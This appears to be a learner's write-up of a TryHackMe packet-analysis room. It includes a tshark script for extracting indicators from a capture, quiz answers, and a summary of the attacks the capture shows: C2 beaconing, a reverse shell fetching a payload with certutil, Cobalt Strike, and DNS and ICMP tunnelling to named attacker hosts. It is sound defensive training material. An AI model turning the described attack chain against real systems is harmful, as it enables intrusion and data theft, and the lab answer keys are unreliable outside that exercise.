#!/bin/bash
PCAP="${1:-/home/ubuntu/captures/investigation.pcap}"
OUT="${2:-/home/ubuntu/evidence/iocs}"
mkdir -p "$OUT/http_objects"

# External destination IPs
tshark -r "$PCAP" -q -T fields -e ip.dst \
  -Y "not ip.dst in {10.0.0.0/8 172.16.0.0/12 192.168.0.0/16}" \
  | sort -u > "$OUT/external_ips.txt"

# HTTP hostnames
tshark -r "$PCAP" -q -T fields -e http.host \
  -Y "http.request" | sort -u | grep -v '^$' > "$OUT/http_hosts.txt"

# TLS SNI values
tshark -r "$PCAP" -q -T fields -e tls.handshake.extensions_server_name \
  -Y "tls.handshake.type == 1" | sort -u | grep -v '^$' > "$OUT/tls_sni.txt"

# DNS queries
tshark -r "$PCAP" -q -T fields -e dns.qry.name \
  -Y "dns.flags.response == 0" | sort -u | grep -v '^$' > "$OUT/dns_queries.txt"

# JA4 fingerprints
tshark -r "$PCAP" -q -T fields -e tls.handshake.ja4 \
  -Y "tls.handshake.type == 1" | sort -u | grep -v '^$' > "$OUT/ja4_fingerprints.txt"

# All HTTP-transferred objects, then hash them
tshark -r "$PCAP" --export-objects http,"$OUT/http_objects/" >/dev/null 2>/dev/null
( cd "$OUT/http_objects" && sha256sum * 2>/dev/null > "$OUT/extracted_hashes.txt" )

echo "IOC extraction complete. Output in: $OUT"
```

Navigate to `/home/ubuntu/scripts/`, then run the script as shown below: IOC Pipeline Execution

```bash
ubuntu@tryhackme:~/scripts$ chmod +x extract_iocs.sh
ubuntu@tryhackme:~/scripts$ ./extract_iocs.sh
IOC extraction complete. Output in: /home/ubuntu/evidence/iocs
```

**Query Explanation:** Makes the IOC extraction shell script executable (`chmod +x`) and runs it against the capture file to generate the structured indicator files and hash manifests.

Navigate to `/home/ubuntu/evidence/iocs/` and examine the output files to verify the external IP output: External IPs Verification

```bash
ubuntu@tryhackme:~/evidence/iocs$ ls
dns_queries.txt  external_ips.txt  extracted_hashes.txt  http_hosts.txt  http_objects  ja4_fingerprints.txt  tls_sni.txt
ubuntu@tryhackme:~/evidence/iocs$ cat external_ips.txt
185.213.154.201
194.165.16.56
[additional rows omitted]
```

We can clearly see that both C2 and exfiltration destinations are present alongside the secondary actor host, the ICMP tunnel destination, and the SSH-on-443 tunnel destination. The `203.0.113.x` addresses are intermediate redirect hosts, and the upstream public DNS resolver is expected as benign in the per-IP context but flagged here for completeness so a reviewer can dismiss it quickly. Detection engineering ingests the IPs and SNI list. Threat intelligence ingests the hashes. Incident response receives an evidence-ready handoff in minutes. 

**Forensics Value:** Attackers often abuse protocols like DNS and ICMP, or run protocols on non-standard ports (like SSH on 443), to bypass firewall rules and evade detection. By isolating long alphanumeric subdomains, inspecting non-standard ping payloads for gzip magic bytes, and scanning for mismatched protocol handshakes, we identify covert communication channels. Wrapping these checks into an automated IOC pipeline ensures reproducible, rapid output for incident response triage.

**Answer the questions below**

> Run the DNS tunnel hunting filter on the PCAP. What parent domain do the long-subdomain queries target?
> 

 [exfil.fastsync-cdn.net](http://exfil.fastsync-cdn.net/)

![image.png](L2%20-%2012%205%20Advanced%20Packet%20Analysis/image%205.png)

> How many unique external IPs does extract_iocs.sh write to external_ips.txt?
> 

 8

![image.png](L2%20-%2012%205%20Advanced%20Packet%20Analysis/image%206.png)

### Task 8 - Conclusion

In this room, we used Wireshark and TShark to answer the investigative questions that logs alone could not resolve. We started with TShark orientation, moved through protocol dissection and stream reconstruction, extracted files and credentials as concrete deliverables, identified exfiltration and protocol abuse at the packet level, and closed with automated evidence extraction pipelines. Some of the key points covered are:

- Packet captures are ground-truth evidence; logs are summaries derived from them
- Every packet analysis task should begin with a specific question, not an open-ended browse
- TShark and Wireshark share the same engine; choose the interface that fits the job
- Stream following is the fastest route from raw packets to readable session content
- File extraction produces hashes that confirm or refute suspicions in seconds
- Protocol abuse (DNS tunneling, ICMP tunneling, port mismatches) is only visible at the packet layer
- The IOC extraction pipeline is reusable across any future PCAP

🛡️ **Advanced Packet Analysis**

🌐 Network logs provide valuable visibility, but packet captures can reveal the details hidden behind those summaries. For a SOC Analyst, **Wireshark and TShark** provide the ability to move from “a connection occurred” to understanding exactly what happened inside the session.

🔎 The analysis started with **network reconnaissance detection**. Filtering TCP SYN packets targeting SMB port `445` revealed that `10.14.22.88` was scanning multiple internal hosts. With **87 unique destination IPs**, the activity matched the behavior of a TCP SYN/stealth scan and mapped to **MITRE ATT&CK T1046 – Network Service Discovery**.

🚨 The next focus was the external host `194.165.16.56`. The capture contained **23 plain HTTP beacon requests**, with repeated timing, similar traffic patterns, the same URI, a suspicious User-Agent impersonating Internet Explorer 11, and a Base64-encoded value inside the Cookie field. These characteristics provided strong evidence of **C2 beaconing**.

🧩 Stream reconstruction is one of the most valuable techniques in packet analysis. Using **Follow → TCP Stream**, it becomes possible to reconstruct application-layer communication and identify commands, credentials, downloaded files, and attacker activity that connection-level logs cannot expose.

🔐 Cleartext **FTP credentials** were also visible in the capture, demonstrating the risk of legacy protocols. The reconstructed session showed authentication followed by retrieval of a sensitive database export. This is a strong example of why encrypted protocols and secure authentication mechanisms matter in enterprise environments.

💻 Another TCP stream exposed a **reverse shell**, where the attacker interacted with a Windows system and used `certutil.exe` to retrieve an additional payload. The same session contained PowerShell activity used to package files from the Documents directory, illustrating a multi-stage attack chain.

📦 PCAP artifact extraction added another layer of evidence. Wireshark and TShark were used to extract HTTP objects, identify a Windows PE executable disguised with a `.pdf` extension, calculate **SHA256 hashes**, and correlate those hashes with a threat intelligence feed. The extracted executable was associated with **Cobalt Strike**.

🔬 Encrypted traffic does not mean there is no visibility. TLS handshake analysis provided useful metadata such as the **certificate Common Name and JA4 fingerprint**. In this case, the JA4 fingerprint was:`t13d040400_98dd3bb0ed34_34f36fd09b12`

This demonstrates how TLS fingerprinting can provide detection opportunities even when application payloads cannot be decrypted.

🌐 Protocol abuse was another important detection area. Long, high-entropy DNS subdomains and frequent TXT queries pointed toward **DNS tunneling**, while oversized ICMP packets containing gzip magic bytes indicated potential **ICMP tunneling**.

⚠️ Protocol-port mismatches can also reveal suspicious behavior. Detecting an `SSH-2.0` banner over TCP/443 demonstrated how attackers can hide SSH traffic behind a port normally associated with HTTPS.

⚙️ Automation brings all these techniques together. A TShark-based IOC extraction pipeline can automatically collect **external IPs, HTTP hosts, DNS queries, TLS SNI values, JA4 fingerprints, transferred files, and SHA256 hashes**, creating a structured package for Threat Intelligence and Incident Response teams.

🧠 **The biggest takeaway for SOC Analysts:** PCAP analysis is not simply about looking at packets. It is about asking focused questions, following the evidence, correlating multiple protocols, reconstructing sessions, extracting artifacts, and converting technical observations into actionable IOCs.

🎯 A strong Blue Team workflow combines **SIEM + EDR + Zeek + Wireshark/TShark + Threat Intelligence**. Each layer provides a different perspective, and together they can turn fragmented telemetry into a complete attack story.

💡 **Network traffic is evidence. The more effectively we can dissect it, the better we can detect, understand, and respond to sophisticated threats.**

#CyberSecurity #BlueTeam #SOC #SOCAnalyst #ThreatHunting #Wireshark #TShark #PCAPAnalysis #NetworkSecurity #NetworkForensics #DFIR #IncidentResponse #ThreatDetection #CobaltStrike #C2 #DNS #DNSTunneling #ICMPTunneling #JA4 #ThreatIntelligence #CyberDefense #DetectionEngineering #TryHackMe

Memory